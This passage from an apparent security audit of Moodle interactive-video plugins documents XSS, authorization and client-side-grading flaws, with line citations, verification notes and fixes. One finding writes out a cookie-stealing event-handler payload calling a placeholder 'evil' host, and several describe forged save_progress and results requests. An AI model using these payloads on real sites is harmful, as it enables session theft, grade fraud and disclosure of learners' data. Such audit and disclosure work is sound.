- cm.mustache:69 on both branches — data-activityname="{{activityname}}", outside any {{#hasname}} block. Exact line cited in the claim is correct.
- add_alternative_content_data() calls get_formatted_content(['noclean' => true]) with no visibility test; cm/activity.mustache:141-145 on both branches prints {{{altcontent}}} whenever non-empty. Line numbers cited are correct.
- course/classes/cm_info.php:801 get_formatted_content() only calls obtain_view_data(); update_user_visible() (same file) sets uservisible=false but never clears $this->content or $this->name. Verified by reading the method in full.
- mod/label/lib.php:164 sets $info->content in the STATIC label_get_coursemodule_info(), so a hidden label body is present in modinfo for every user. This is what makes the altcontent leak real rather than theoretical.
- cmname::has_name() is indeed the only gate: "return $this->mod->is_visible_on_course_page() && $this->mod->url;".

SCOPE: course/classes/modinfo.php:258-263 get_cm() throws moodle_exception('invalidcoursemoduleid') when the cmid is absent from the course, so the disclosure is within-course only — as the claim already states.

ANONYMOUS FRONT-PAGE PATH: lib/moodlelib.php:2792-2812 — with $CFG->forcelogin empty and no $cm argument (this call passes none), execution reaches the $issite branch at :2804 and returns without login. Confirmed.

DEAD CODE CLAIM: grep -rn "get_updated_cm" across the entire plugin (build maps included), the mod repo, and all fifteen ~/Downloads/iv/moodle-local_iv* companions returns exactly one hit, ajax.php:276. No caller exists.

TWO MINOR IMPRECISIONS (do not change the finding, worth carrying into the report):
1. add_availability_data() returns early with modavailability=null when !$this->mod->visible, so the availability partial is NOT disclosed for hidden modules — only for visible-but-availability-restricted ones. The claim lists "the availability/completion partials" among what leaks for hidden modules; that half is wrong for hidden, right for restricted.
2. get_section_info() is by section NUMBER, not id, and returns null on miss, which then TypeErrors against cmitem's section_info parameter. So the attacker must pass a real section number (0 always works) — trivial, but the parameter name in the plugin ("sectionid") is misleading and the exploit text should say "section number".

SEVERITY: medium stands. The rubric's "high" tier wants cross-user/cross-course read; get_cm() confines this to the single course the caller may already enter, and the rubric's "critical" unauthenticated tier wants cross-course reach, which the front-page case does not have (SITEID is one course). Within-course disclosure of hidden activity names and unpublished label bodies to any course participant, plus anonymous disclosure of front-page hidden content, is squarely medium.

</details>

---

### [local_ivplaylist] Section name is interpolated unescaped into a data- attribute in the hand-built dropdown HTML

**Where:** `ivplaylist/ajax.php:158-173 (attribute at :167), rendered through templates/panel.mustache:35`  
**Verification verdict:** CONFIRMED (high confidence)

The dropdown is concatenated by hand and the section name is placed into data-sectionname="' . $section['name'] . '" with no escaping. The value comes from $format->get_section_name() (:135), which for format_topics is format_string($section->name) (course/format/topics/lib.php:65-72). core\formatting::format_string escapes only < and > (formatting.php:119-124) and never touches the double quote, so a quote in a section name terminates the attribute. panel.mustache:35 then triple-stashes the whole string as {{{dropdownlist}}}, and main.js:103 appends it into the live page.

**How it fails:** Caller: a user with moodle/course:update in the course — the ordinary editing teacher — who renames a section to `Week 1" onmouseover="fetch('//evil/'+document.cookie)` (or any handler; < and > are escaped so a new tag cannot be opened, but an event-handler attribute on the existing span can).

Victim: every learner who opens the playlist sidebar on any interactive video in that course. render_panel emits <span ... data-sectionname="Week 1" onmouseover="fetch(...)" data-delegatedcm="0">, main.js:103 appends it, and the handler fires on hover — the dropdown items are the primary control of the panel, so a hover is the expected interaction.

Get: script execution in each learner's session in the context of the Moodle origin. moodle/course:update already carries RISK_XSS, so a teacher scripting their own course's learners is a partly accepted risk on a Moodle site; what makes this a plugin defect rather than site policy is that format_string's contract is being relied on for an attribute context it does not cover, so the plugin re-opens a hole core had closed. The same string is also written into the <h5> body at :170, where the tag-stripping does hold.

**Suggested fix:** Escape for the attribute context — s($section['name']) on every interpolated value at :165-169 — or, better, drop the string concatenation and render the dropdown from a Mustache template with {{name}} double-stashed, which is the fleet rule (zero hand-written HTML in plugin code). Note that the same escaping is missing on data-current, data-sectionid and data-delegatedcm; those are ints today but should not depend on that.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Confirmed as written, with one strengthening correction. At ivplaylist/ajax.php:167 the course section name is interpolated into data-sectionname="..." with no escaping; the value comes from $format->get_section_name() (ajax.php:135) = format_string(), which escapes neither the double quote nor anything else quote-related. The finding attributes this to the < / > branch at core formatting.php:119-124 (correct, and that branch is the default since $CFG->formatstringstriptags defaults to 1), but the immunity is broader: with that setting disabled, clean_text() short-circuits via is_purify_html_necessary() (weblib.php:1012-1050), which uses ENT_NOQUOTES and returns false for a string whose only special character is a quote — so HTMLPurifier never runs either. The quote reaches the attribute on every configuration. Sink and exploitation path are exactly as described (panel.mustache:35 triple-stash, main.js:103 jQuery append, event-handler attribute on the existing span, learners as victims). The severity label should be low rather than medium: the only principal who can set a section name holds moodle/course:update, which core declares with RISK_XSS, and the victims are learners of that same course, so nothing crosses a boundary Moodle itself enforces. It is still a real defect — the plugin is relying on format_string in an attribute context its contract does not cover — and the fix is s() around the value at :167.

**Severity:** medium -> low. The mechanism is real but no trust boundary is crossed: the only principal who can set a section name holds moodle/course:update, which core declares with RISK_XSS (moodle-502/public/lib/db/access.php:845-855), and the audience is learners in that same course. That is the accepted risk of the capability. Keeping it at medium is defensible only for consistency with the existing templates/player/startscreen.mustache rating in mod_interactivevideo, which was written up with the identical rationale; on the rubric as stated ("low: hardening"), low is the more accurate label. Either way it is worth fixing, because the plugin is relying on format_string's contract in an attribute context that contract does not cover.

Every link in the chain was read and holds.

1. Concatenation and attribute: ivplaylist/ajax.php:158-173, with `'" data-sectionname="' . $section['name']` at line 167 and the <h5> body at line 170. Citation exact.

2. Value source: `'name' => $format->get_section_name($sectionorder)` at ajax.php:135. format_topics::get_section_name() returns format_string($section->name, true, ['context' => ...]) — moodle-405/course/format/topics/lib.php:65-73, same code at moodle-502/public/course/format/topics/lib.php:106-119. (course_format::get_section_name() in base.php:586 is only the numeric fallback for formats without a stored name, so it cannot carry attacker text.)

3. format_string never escapes the double quote. moodle-502/public/lib/classes/formatting.php:118-131: the escaping branch is `str_replace(['<', '>'], ['&lt;', '&gt;'], strip_tags($string))` at lines 119-124 — the cited range is right. I also checked the branch the finding did not mention: $CFG->formatstringstriptags defaults to 1 (public/admin/settings/appearance.php:230), but even with it disabled the else branch calls clean_text(), and is_purify_html_necessary() (public/lib/weblib.php:1012-1050) tests with htmlspecialchars($text, ENT_NOQUOTES, ...) — a string whose only special character is a double quote compares equal and the function returns false, so HTMLPurifier never runs. The quote survives on BOTH branches, which makes the finding stronger than stated, not weaker.

4. The restriction to an event-handler attribute (rather than a new tag) is also correct, and I verified the striptags-off case the finding did not consider: `<img ...` matches preg_match('|<[^pesb/]|') and forces purification; `<p onmouseover=...>` fails the p-tag restoration regexes and also purifies. So a quote-breakout onto the existing <span> is genuinely the only route.

5. Sink confirmed: templates/panel.mustache:35 renders {{{dropdownlist}}} triple-stashed into #section-dropdown. Note the AMD source is absent from this checkout (only amd/build/main.min.js + .map exist); extracting sourcesContent from amd/build/main.min.js.map confirms `$('#wrapper').append(section);` at line 103 of ../src/main.js, so the main.js:103 citation is accurate. jQuery .append() parses via innerHTML and preserves event-handler attributes. main.js:131-140 binds the click handler that reads data-sectionname, confirming the dropdown items are the panel's primary control, so hover is an expected interaction rather than a contrived one.

6. Reachability: ajax.php:45 gates this branch on !$PAGE->user_is_editing(), so it is the non-editing path — learners are exactly the audience. require_sesskey() and require_course_login($courseid) at ajax.php:34-35 authenticate the request but do nothing to the string. The section filter at ajax.php:147-156 drops hidden sections for users without moodle/course:viewhiddensections, which does not affect a visible poisoned section.

7. No cheaper injection route: the delegated-subsection name resolves to a mod_subsection instance name, which needs moodle/course:manageactivities — also RISK_XSS. data-current, data-sectionid and data-delegatedcm are all integers.

One correction of detail, not of substance: the finding says the tag-stripping "does hold" at line 170. That is true under the default formatstringstriptags=1; if an admin disables it, line 170 is protected by clean_text/HTMLPurifier instead, so the conclusion stands either way.

Fix: pass the name through s() for the attribute at :167 (and keep format_string's output for the :170 body). This is the same class as the startscreen.mustache poster-image finding already tracked in the mod's CLAUDE.md, and the same remedy.

</details>

---

### [local_ivpoll] Learners can read the aggregate result and vote count of any poll on the site, including polls they cannot see

**Where:** `ivpoll/classes/external/get_results.php:125-149 (count :127-131; aggregate refetch :139-142; item load :143)`  
**Verification verdict:** CONFIRMED (high confidence)

When `userid` equals the caller's own id, the escalation check at :110-116 is skipped entirely. The returned `records` are user-scoped, but two other values are not: `counts` is `count_records($logtable, ['char1' => 'poll', 'cmid' => $params['cmid'], 'annotationid' => $params['annotationid']])` (:127-131) over the caller's raw ids, and with `includeaggregates = true` the code deliberately refetches with `useridfilter = 0` (:140), loads the item by annotationid alone (:143, IGNORE_MISSING, no module binding) and returns the full per-option tally as `summary` (:146-147). The item's `char2` "display poll results" setting and the client's submitted/closed gating (utils.js:400-404) are enforced only in JavaScript — the web service returns the summary whenever the flag is set on the request.

**How it fails:** Caller: any student. They call local_ivpoll_get_results with contextid = their own activity's module context, userid = <own id>, includeaggregates = 1, and cmid/annotationid pointing at a poll in any other course. The response's `summary` gives the per-option counts and percentages of that foreign poll and `counts` gives its total participation. Within their own course, the same call reads the tally of a poll whose author set char2 = 0 (results hidden) or which is still open and unanswered — both cases the UI is supposed to withhold. Also supplies the option-value vocabulary needed to make the submit_poll cross-course write land on the first try.

**Suggested fix:** Bind the aggregate to the derived module as above, and honour the item's own settings server-side: refuse the summary unless `$item->char2` is set and (the caller has already voted or the due date has passed), or the caller holds the report capability in the derived context. Compute `counts` from the same bound query.

<details><summary>Independent verification</summary>

**Severity:** Keep medium, but note the fleet rubric read literally puts this at high ("cross-course read for a user with only a common capability, e.g. :view"). Medium is defensible only because what crosses the boundary is an aggregate tally with no per-user identity; the teacher variant described in the notes is a genuine cross-course read of per-user rows and is high on any reading.

Claim survives verification exactly as written; every cited line is correct.

Verified guard chain before the leak (all satisfiable by an ordinary enrolled student): get_results.php:96 context::instance_by_id(caller's contextid); :99 $cm = get_coursemodule_from_id('', $context->instanceid) — derived from the CONTEXT, never from $params['cmid']; :105 require_login($course, false, $cm); :108 require_capability('mod/interactivevideo:view', $context). There is no assertion anywhere in the file that $cm->instance == $params['cmid'] or that the item at $params['annotationid'] belongs to $cm, so both ids stay free variables through every query.

Escalation gate at :110-116 is inside `if ($params['userid'] != $USER->id)`, so userid=<own id> skips it — confirmed.

counts: :127-131 count_records($logtable, ['char1' => 'poll', 'cmid' => $params['cmid'], 'annotationid' => $params['annotationid']]) — raw caller ids, confirmed.

summary: :137 `if ($params['includeaggregates'])`, :139-142 refetch with useridfilter = 0, :143 $DB->get_record($itemtable, ['id' => $params['annotationid'], 'type' => 'poll'], '*', IGNORE_MISSING) with no module binding, :145-147 parse_poll_options + build_result_summary + json_encode, returned at :155. helper.php:224-248 confirms the summary is a map of option value => [count, percentage].

Client-only gating confirmed. This checkout ships no amd/src (only amd/build), so I recovered the source from sourcesContent in amd/build/utils.min.js.map; the cited lines match that source: :358 `let showResults = annotation.char2 == 1`, :365 `showResultsSetting`, :377 `includeaggregates: report || showResultsSetting`, :400-404 `if (args.includeaggregates) { ... showResults = report || (showResultsSetting && (submitted || pollClosed)); }`. The server never reads char2 and never reads `submitted`/`closed`. :371 also confirms `cmid: annotation.annotationid`, i.e. the instance id, as the domain facts state.

Reachability: db/services.php:31-37 declares local_ivpoll_get_results with ajax => true and services => [MOODLE_OFFICIAL_MOBILE_SERVICE], with no 'capabilities' key, so the only access control is what execute() performs.

Refinement 1 (precision, not a refutation): the aggregate refetch is only unrestricted when `filter` is neither 'group' nor 'grouping'. With filter='group' the branch at :207-225 calls groups_get_activity_allowed_groups($cm) against the CALLER's own $cm, so the group id list comes from the wrong course and the tally would be restricted or empty. `filter` is PARAM_RAW and caller-supplied, so the attacker simply sends 'all' (which is what the client sends by default anyway, utils.js:376). Worth stating in the exploitation path so a reproduction does not accidentally pick the group filter.

Refinement 2 (amplification the finding understates): the escalation check at :110-116 evaluates has_capability('moodle/grade:viewall'|'mod/interactivevideo:grade') in the CALLER's own context, not in the context of the poll named by cmid/annotationid. Any teacher — a capability held in their own course only — therefore passes it and can then set userid=<any user id> with a foreign cmid/annotationid, taking the :255-262 branch, which returns l.* rows (userid, text1 vote array, timecreated, completionid) for that user's votes in another course entirely. That is a cross-course read of per-user vote data, strictly worse than the self-userid aggregate path, and it comes from the same missing object-to-context binding, so one fix closes both. Recommend the fix be stated as: resolve the course module from the item row at $params['annotationid'] (or assert $cm->instance === $params['cmid']) and run require_login/require_capability against THAT context, then use $cm->instance for every query in place of $params['cmid'].

Fix note: because interactivevideo_log.cmid holds the INSTANCE id while $cm derived from the context gives course_modules.id, the binding assertion is $cm->instance == $params['cmid'], not $cm->id == $params['cmid'] — getting that backwards would break every legitimate call.

</details>

---

### [local_ivpoll] groupid is trusted and group separation is not enforced

**Where:** `ivpoll/classes/external/get_results.php:193-203, 241-247`  
**Verification verdict:** CONFIRMED (high confidence)

The `groupid > 0` branch injects the parameter straight into the membership subquery (:194-197) without checking that the group belongs to `$cm->course` or that the caller may see it — `groups_get_activity_allowed_groups($cm)` is consulted only in the `filter === 'group'` branch (:209), which the caller bypasses simply by sending a groupid. And when that branch finds no allowed groups it sets `$nogroup = true` and falls through to :241-247, which returns EVERY vote row for the poll — the failure mode of "you may see no groups" is "you see everything". The client takes groupid from the page URL (utils.js:354-355), so it is caller-controlled by construction.

**How it fails:** Caller: a teacher restricted to SEPARATEGROUPS on an activity, or any caller who already passes the userid=0 gate. Sending groupid = <a group id from another group, another activity, or another course> with userid = 0 returns the vote rows of exactly that group's members, defeating the separation the activity's groupmode is supposed to impose. Alternatively, sending filter = 'group' as a user whose allowed-group list is empty (a teacher with SEPARATEGROUPS and no group membership) trips the :241 fallback and returns the unfiltered set of all respondents.

**Suggested fix:** Validate the group with groups_get_group($groupid, '*', MUST_EXIST) and assert `$group->courseid === $cm->course`, then require `groups_group_visible($groupid, $course, $cm)` (or membership of `groups_get_activity_allowed_groups($cm)`). Make the empty-allowed-groups case return an empty set, never the unfiltered one.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivpoll_get_results never enforces activity group separation on ANY code path, and additionally trusts the caller-supplied groupid. Both halves of the cited mechanism are confirmed, but the framing of the escalation is wrong: the unvalidated groupid is not what defeats separation, because there is no separation to defeat. get_results.php:248-254 (the default `filter` branch, which is what the client actually sends for report view — utils.js:376 computes filter='all' whenever groupid is absent) already returns EVERY vote row for the poll with no group predicate at all. So a non-editing teacher confined to SEPARATEGROUPS reads all groups' votes with the plainest possible request; no groupid trick is needed. The distinct, additional value of the unvalidated groupid at :193-203 is different: the membership subquery `SELECT gm.userid FROM {groups_members} gm WHERE gm.groupid = :groupid` is constrained by neither `$cm->course` nor `groups_get_activity_allowed_groups($cm)`, so any groupid site-wide is accepted and the endpoint becomes a group-membership oracle — the returned userids are exactly (members of that arbitrary group) INTERSECT (respondents to this poll), which discloses membership of hidden or other-course groups to a caller who holds only moodle/grade:viewall in one course. The $nogroup fallback (:211-212 -> :241-247) is confirmed exactly as claimed and is a third instance of the same absence: "your allowed-group list is empty" resolves to "return everything". Severity medium is correct.

**Severity:** none — medium stands

VERIFIED IN CODE

1. groupid unvalidated — CONFIRMED. ivpoll/classes/external/get_results.php:193-203. `$params['groupid']` is bound straight into the `groups_members` subquery. No check that the group is in `$cm->course`, no `groups_get_activity_allowed_groups()`, no `moodle/site:accessallgroups`. `groups_get_activity_allowed_groups($cm)` appears exactly once in the whole plugin (`grep -rn "groups_get\|groupmode\|accessallgroups" classes/ lib.php` returns only :209), i.e. only inside the `filter === 'group'` branch. The groupid branch is tested FIRST at :193, so the `filter` value cannot force the checked path.

2. $nogroup fallback — CONFIRMED. :211-212 sets `$nogroup = true` on an empty allowed-group list; :241-247 then re-queries with only char1/cmid/annotationid and no group predicate. Core's `groups_get_activity_allowed_groups()` (verified in moodle 5.2 core: lib/grouplib.php) returns `groups_get_all_groups($cm->course, $userid, ...)` for a user without accessallgroups in SEPARATEGROUPS, which is [] for a teacher who belongs to no group. So the empty-allowed-list case does return the unfiltered set. (Note the same fallback is legitimate under NOGROUPS, which is why it reads as benign.)

3. Client sources groupid from the URL — CONFIRMED, at amd/src/utils.js:355 (`const groupid = urlParams.get('group') || 0;`), recovered from amd/build/utils.min.js.map — there is no amd/src in the repo, only tracked build output. Sent at :374, and the request is a plain external function, so the URL is irrelevant to the actual attack: the caller composes the args directly.

GUARDS THAT RUN FIRST (checked, none of them closes it)
- db/services.php: `local_ivpoll_get_results`, type read, ajax => true, MOODLE_OFFICIAL_MOBILE_SERVICE, no 'capabilities' key, no loginrequired => false. Reachable by AJAX and by mobile token.
- :96-108 derives $cm from the caller's contextid when it is a module context, then require_login + `require_capability('mod/<modname>:view', $context)`. Context and $cm are consistent with each other here.
- :110-116 is the real gate: `userid != $USER->id` demands `moodle/grade:viewall` OR `mod/<modname>:grade`. The latter DOES NOT EXIST for this module — interactivevideo/db/access.php declares only addinstance, edit, viewreport, editreport, manage, view — so `has_capability()` emits a debugging notice and returns false, leaving `moodle/grade:viewall` as the sole key. Core grants that to the `teacher` archetype (verified in lib/db/access.php), i.e. a non-editing teacher, which is precisely the role commonly confined to separate groups. The persona in the finding therefore holds.
- With `userid = $USER->id` the groupid branch ANDs `l.userid = :userid` (:198-201), so a student cannot use it to read anyone else. The finding correctly requires the grader capability.
- helper::filter_poll_vote_records() only drops non-poll rows (helper.php:71-73); it applies no group or user filtering after the query.

WORKING REQUEST
As a non-editing teacher in course A: local_ivpoll_get_results with contextid = a module context in A where they hold mod/interactivevideo:view, cmid/annotationid = that poll, userid = 0, filter = anything, groupid = <any group id on the site>. Response `records` is the JSON of full log rows (l.*, including userid) for members of that group who answered the poll. Or the same request with filter = 'group' and groupid = 0 while belonging to no group: the :241 fallback returns every respondent.

ADJACENT, NOT PART OF THIS FINDING (flagging so it is not lost, and so it is not double-counted)
The same lines carry a larger defect of the fleet's authority-from-the-object class: `l.cmid = :cmid` and `l.annotationid = :annotationid` (:185, :189-190) bind `$params['cmid']` and `$params['annotationid']` directly, and nothing anywhere asserts they belong to the `$cm` that was authorised — `$cm->instance` is never compared against `$params['cmid']`. `$params['cmid']` is the interactivevideo INSTANCE id (see utils.js:371, which sends `annotation.annotationid` into `cmid`). A teacher holding moodle/grade:viewall in one course can therefore pass their own contextid and any other course's instance id and read that poll's vote rows. The count at :127-131 uses the same unvalidated `$params['cmid']`. That should be raised as its own finding at high, since it does not depend on groups at all.

</details>

---

### [local_ivquestion] The answer key is shipped to every learner: correct flags and per-option feedback are stored in interactivevideo_items.text1, which the mod returns on a :view capability

**Where:** `ivquestion/classes/main.php:main.php:94-130 (options with 'correct' emitted at :129-132, whole row echoed as 'args' at :132); consumed client-side at question-behavior.js:47, :161, :86-90; delivered by mod ajax.php:109-121`  
**Verification verdict:** CONFIRMED (high confidence)

The plugin stores its options — including correct: 1/0 and each option's feedback — as JSON in interactivevideo_items.text1 (written by option-editor.js:32-47 into the hidden text1 element, helper.php:104-105). get_content() decodes text1 and returns the full option array, correct flags intact, in the render JSON ('options' at main.php:130), and additionally returns the entire raw item row as 'args' at main.php:132. Independently, the mod's get_items action (ajax.php:109-121) requires only mod/interactivevideo:view and echoes complete interactivevideo_items records, text1 included. question-behavior.js:47 confirms the design depends on this — it does JSON.parse(annotation.text1) in the learner's browser to score the answer. No server-side path strips 'correct' or 'feedback' before the data reaches a learner.

**How it fails:** Actor: any enrolled student with mod/interactivevideo:view. Before answering, the student opens devtools and reads window.ANNOS (or POSTs action=get_items with their own sesskey and the instance id to /mod/interactivevideo/ajax.php, or simply reads the fragment response for the question) and inspects text1. The JSON names every option's id and its correct flag, plus the feedback text the teacher wrote for each. The student picks the options with correct == 1 and answers perfectly, every time, on every question in the activity. No forged request is needed — the data is delivered as part of normal playback. The same disclosure hands over teacher-authored per-option feedback that is meant to be revealed only after a submission.

**Suggested fix:** Strip the answer key on the way out. main.php::get_content() must unset 'correct' and 'feedback' from each option (and must not echo the raw row as 'args') whenever the caller lacks mod/interactivevideo:edit and the interaction is not already completed by that user. The deeper fix is to stop scoring in the browser (see the next finding), at which point the client never needs the key at all; until then the mod's get_items must also filter text1 for content types that hold answer data, since it is that endpoint, not this plugin, that hands out the whole row.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Unchanged in substance; one line reference corrected. The 'options' key (with per-option `correct` and `feedback` intact) is emitted at ivquestion/classes/main.php:131, not :130; 'args' => $arg (the entire raw interactivevideo_items row, text1 included) is at :132 as cited. Everything else in the finding verifies exactly.

**Severity:** keep medium

CONFIRMED. Every link in the chain reads as claimed.

STORAGE. classes/helper.php:103-105 adds `text1` as a hidden PARAM_RAW element. The repo ships no amd/src, so option-editor.js was recovered from amd/build/option-editor.min.js.map: its updateJSON() at :32-47 pushes {id, correct, text, feedback} per option row and JSON.stringify's the array into the hidden text1 field. Correct flags and teacher-authored per-option feedback therefore live in interactivevideo_items.text1.

EMISSION. classes/main.php:94 json_decodes $arg['text1']. The array_map at :113-120 overwrites only $option['text'] and $option['feedback'] (format_text) and returns the rest of the option array verbatim, so `correct` survives. It is emitted at :131 as 'options', and the entire unfiltered $arg row is emitted again at :132 as 'args'. No server-side redaction anywhere in the file.

DELIVERY. ajax.php:109-121 (`case 'get_items'`) resolves the instance context via resolve_instance_context(), then require_capability('mod/interactivevideo:view', $modulecontext), then echoes interactivevideo_util::get_items(). locallib.php:113-132 is a bare $DB->get_records('interactivevideo_items', ['annotationid' => $interactivevideo]) with only a formattedtitle added at :128-130 — no column projection, no field filtering, no role-dependent branch. text1 goes to any user holding :view.

LEARNER PATH IS THE SAME PATH. amd/src/viewannotation.js:344-357 is the player's own getAnnotations() call to action=get_items, and :419 assigns the resulting rows to window.ANNOS. A student needs no forged request at all — the full rows are in a global in their own browser.

CONSUMPTION. question-behavior.js (from amd/build/question-behavior.min.js.map): :47 `JSON.parse(annotation.text1 || '[]')`; :86-90 marks options where `opt.correct == 1`; :161 `options.filter(opt => opt.correct == 1)`. All three cited lines are exact.

ADDITIONAL FACT FOUND, strengthens rather than refutes. Grading is entirely client-side: :208-224 computes `score` in the browser from the same client-held key, and :229-240 dispatches iv:correct / ivquestion:answered with that score. So text1 is not just leaked, it is the sole grading authority — the disclosure is the visible half of a client-side-trust problem. (Worth raising as a separate finding; it is outside this claim's scope.)

REFUTATION ATTEMPTS THAT FAILED. (a) No capability above mod/interactivevideo:view guards get_items. (b) get_items() applies no filtering; the only optional filter ($hascompletion at :122-127) drops whole rows, never columns, and is not passed by ajax.php. (c) The `'pro' => true` / can_used() licensing gate in get_property() controls whether the content type is enabled site-wide, not what it emits once enabled. (d) templates/option.mustache and main.mustache carry the `correct` checkbox but are the AUTHORING templates; the learner template templates/question.mustache:52 exposes `correct` only under {{#fromreport}} — so the template layer is not the leak, which is why the mod-level get_items path is the right citation.

SEVERITY. Medium is the right call. It is not cross-user or cross-course, so it does not reach the `high` bar, and it is not low-value: it hands over the answer key and the post-submission feedback for every question in the activity to any enrolled student.

</details>

---

### [local_ivquestion] Grading is entirely client-side: a learner can claim completion and full XP on any question, including completiononanswercorrect

**Where:** `ivquestion/amd/src/question-behavior.js (recovered from amd/build/question-behavior.min.js.map):question-behavior.js:157-240 (scoring at :161, :208-224; completion gate at :235-240); XP computed at utils.js:140-146; submitted at utils.js:166-174; server accepts at mod locallib.php:597-616`  
**Verification verdict:** CONFIRMED (high confidence)

The entire assessment decision happens in the browser. checkAnswer() computes score from the client's own copy of the option set (:161, :208-224), and the 'ivquestion:answered' event that triggers completion is gated in JS by `annotation.completiontracking == 'answer' || (annotation.completiontracking == 'answercorrect' && score == 1)` (:235-240). utils.js:140-146 then derives details.xp = score * annotation.xp (or the full amount when settings.awardfullpoints is set) and utils.js:168 hands it to toggleCompletion. The server-side counterpart, interactivevideo_util::save_progress(), verifies only that the toggled id is a real gradable interaction of this activity and clamps xp to that interaction's configured maximum (locallib.php:604-616). It never re-scores the answer, never checks the submitted option ids against the correct ones, and never enforces the answercorrect condition. The plugin ships no server-side scorer — computeQuestionScore (utils.js:245-271) is JS, used only to build the report summary.

**How it fails:** Actor: any enrolled student with mod/interactivevideo:view. The student POSTs to /mod/interactivevideo/ajax.php with action=save_progress, their own sesskey, id=<instance id>, uid=<their own userid>, markdone=1, and completiondetails={"id":<question item id>,"hasDetails":true,"xp":<the interaction's configured xp>,"percent":1,"reportView":"##..."}, with details set to a plausible selected-options array or omitted. The server accepts it: the id is a real gradable item and the xp equals the maximum, so the clamp is a no-op. The item is marked complete, earned XP is summed from the submitted details, completionpercentage is recomputed and the activity grade is pushed to the gradebook. This works with zero correct answers and works identically on interactions configured completiononanswercorrect, whose 'must be right' rule exists only in the JS branch at :235-240. The student can loop it over every question item id returned by get_items and reach 100% on the activity without watching the video.

**Suggested fix:** Score on the server. Give the plugin a server-side scorer that reads the option set from the item row, reads the submitted selection, and computes the score — mirroring computeQuestionScore (utils.js:245-271) in PHP — and have the mod's save_progress delegate the xp and the completion decision for hascompletion items to the owning content type instead of accepting the client's numbers. The submitted selection must be the authority for both the log row and the XP; the client's xp/percent/score should be ignored entirely rather than merely clamped. This is the same change that removes the need to ship the answer key (previous finding).

<details><summary>Independent verification</summary>

**Correction from the verifier:** Confirmed as written, with two immaterial refinements. (1) ajax.php:193-229 requires the full parameter set (contextid, c, percentage, completeditems, g, gradeiteminstance, xp, completiondetails, details, markdone, annotationtype, updatestate, courseid) plus sesskey, or it throws; the exploit request must carry them all. (2) The client's `percent` inside completiondetails does not set the activity percentage — locallib.php recomputes completionpercentage from the merged completeditems (calculate_completion_percentage) — but since the forged toggle adds the item to completeditems, the result is the same. Everything else holds exactly: no server-side re-scoring, no answercorrect enforcement, XP clamped only to the item's configured maximum.

**Severity:** medium (unchanged)

Verified line by line.

Client side (recovered from amd/build/*.min.js.map; the repo ships no amd/src):
- question-behavior.js:157 checkAnswer(); correctOptions derived from the client's own `options` array at :161; score computed at :208-224 (let score = 0 at :208, per-answer arithmetic at :217).
- Completion gate is JS-only at :235-240 — `!annotation.completed && (annotation.completiontracking == 'answer' || (annotation.completiontracking == 'answercorrect' && score == 1))` then triggerQuestionEvent('ivquestion:answered'). Confirmed at :236-237.
- utils.js:141 `details.xp = (e.detail.score * annotationXp).toFixed(2)`; :143-144 full points when settings.awardfullpoints == 1; :168 `await self.toggleCompletion(annotation.id, 'mark-done', 'automatic', details)`.
- computeQuestionScore (utils.js:245) is JS, used for the report summary only. No server-side scorer exists: classes/main.php declares only get_property() and get_content(); the only PHP mentioning `correct` is main.php:122-136, which sends the correct flags to the browser.

Server side (mod_interactivevideo, branch main):
- ajax.php:25-36 AJAX_SCRIPT, require_sesskey(), require_login().
- ajax.php:193-199 save_progress: resolve_instance_context($id), require_login($cm->course,...), require_capability('mod/interactivevideo:view'), then require_user_access($userid, $modulecontext, 'mod/interactivevideo:editreport'). locallib.php:302-306 returns immediately when (int)$userid === (int)$USER->id, so a learner writing their own row needs only :view.
- locallib.php:597-616 is exactly the cited accept path: json_decode, numeric-id check, membership in get_completion_items($interactivevideo) (locallib.php:336-... — gradable items of this instance inside the trim window), then `$completion->xp = max(0, min((float)$completion->xp, $itemmaxxp))`. No re-scoring, no check of the submitted option ids against the correct ones, no notion of completiontracking at all.
- locallib.php:663-672 stores xp = report_helper::sum_earned_xp(...), which (report_helper.php:376-391) merely sums the client-supplied per-item `xp` for ids present in completeditems; :674-678 recomputes completionpercentage from the merged completeditems; :765-793 resolves the grade item server-side and pushes calculate_grade($record->xp, $totalmax, grademax) to the gradebook.
- The clamp is therefore a no-op when the attacker submits the interaction's configured xp, and completiononanswercorrect is enforced nowhere on the server.

Severity: medium is right. Requires an enrolled user with mod/interactivevideo:view, affects only the attacker's own completion/grade (require_user_access blocks other users' rows without :editreport), so it is grade integrity rather than a cross-user/cross-course breach. Worth adding that the correct-answer flags are shipped to the browser (main.php:122-136), so even without forging the request the answers are readable — the same root cause.

</details>

---

### [local_ivquiz] Grading is entirely client-side and the answer key is shipped to the learner

**Where:** `ivquiz/classes/main.php:87-121 (content returned at 117-120); scoring in amd/build/quiz-submit-persist.min.js.map -> quiz-submit-persist.js:74-138 and 190-329`  
**Verification verdict:** CONFIRMED (high confidence)

`main::get_content()` decodes the stored `content` JSON and returns it in full, format_text'ing only `questiontext`, each option's `text` and `feedback`, and `hint` (main.php:91-100). Every option's `correct` flag travels to the browser untouched — `player.js:175` and `quiz-submit-persist.js:80` read `question.options.filter(x => x.correct)` client-side. All grading then happens in JS: `scoreUncheckedQuestionsSync()` computes `question.score` and `question.success` (quiz-submit-persist.js:104-130), `commitQuizSubmit()` computes `xp` from the weights (quiz-submit-persist.js:210-219, and sets `xp = annotation.xp` outright when `settings.awardfullpoints == 1` at :245-247) and decides `markcomplete` against `completiontracking` (:256-271). Those values are POSTed as `xp`, `g`, `c`, `percentage` and `completiondetails` (completion-keepalive.js:104-125). No PHP in this plugin ever scores anything: `report_summary::infer_question_success()` (report_summary.php:140-155) only reads back the `success`/`score` the client already wrote.

**How it fails:** Who: any enrolled student. Reading the answers: open devtools and inspect the `getcontent` fragment response, or `window.Quiz`/`self.questionbank` — each option carries `correct: 1`. No submission is needed. Forging the result: POST `save_progress` with `xp` set to the interaction's configured maximum and `completiondetails.percent = 1`. The mod does clamp `xp` to the interaction's configured maximum (locallib.php:688-694) and rejects unknown interaction ids, so this is not unbounded grade inflation — but full marks, `completed = 1`, the course-grade contribution via `g`, and a `completiondetails.details` log claiming every question correct are all obtainable without answering anything.

**Suggested fix:** Structurally this needs a server-side grader: keep `correct` out of the payload sent to a learner (strip it in `get_content()` when the caller lacks `mod/interactivevideo:edit`), accept only the selected option ids from the client, and compute score, percent, xp and the completion decision in PHP from the stored `content`. Short of that, at minimum stop shipping the answer key before the learner has answered.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Grading in local_ivquiz is entirely client-side and the answer key is shipped to every learner.

